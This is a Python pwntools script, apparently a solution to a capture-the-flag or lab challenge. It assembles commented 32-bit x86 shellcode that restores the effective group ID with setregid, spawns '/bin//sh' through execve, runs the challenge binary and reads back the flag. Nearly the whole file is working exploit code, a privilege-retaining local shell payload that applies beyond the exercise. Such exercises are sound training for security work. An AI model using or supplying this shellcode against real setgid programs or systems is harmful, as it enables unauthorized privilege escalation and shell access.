from pwn import *
import re

context.arch = 'i386'

# The first few instructions are calling getegid() using syscall 50,
#   then loading the value into EAX and causing the interrupt, which is returned

# The next few instructions are executing setregid() to get the privledged shell
#   It's done by moving the ID into EBX and ECX, then loading syscall 71
#   into EAX and executing it

# Now I needed to put the string "/bin//sh" into memory so I pushed zero
#   into the stack first, then followed by the string in reverse order,
#   followed by moving the current stack pointer (ESP) into EBX so the first
#   arg points to the string

# Now, ECX and EDX are cleared, followed by loading syscall 11 into EAX
#   in order for executing execve() and getting the shell

shellcode = '''
    .att_syntax
    mov $50, %eax
    int $0x80

    mov %eax, %ebx
    mov %eax, %ecx
    mov $71, %eax
    int $0x80

    push $0
    push $0x68732f2f
    push $0x6e69622f
    mov %esp, %ebx
    
    mov $0, %ecx
    mov $0, %edx
    mov $11, %eax
    int $0x80
'''

shellcode_bytes = asm(shellcode)

with open('shellcode.bin', 'wb') as f:
    f.write(shellcode_bytes)

io = process('./shellcode-32')

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
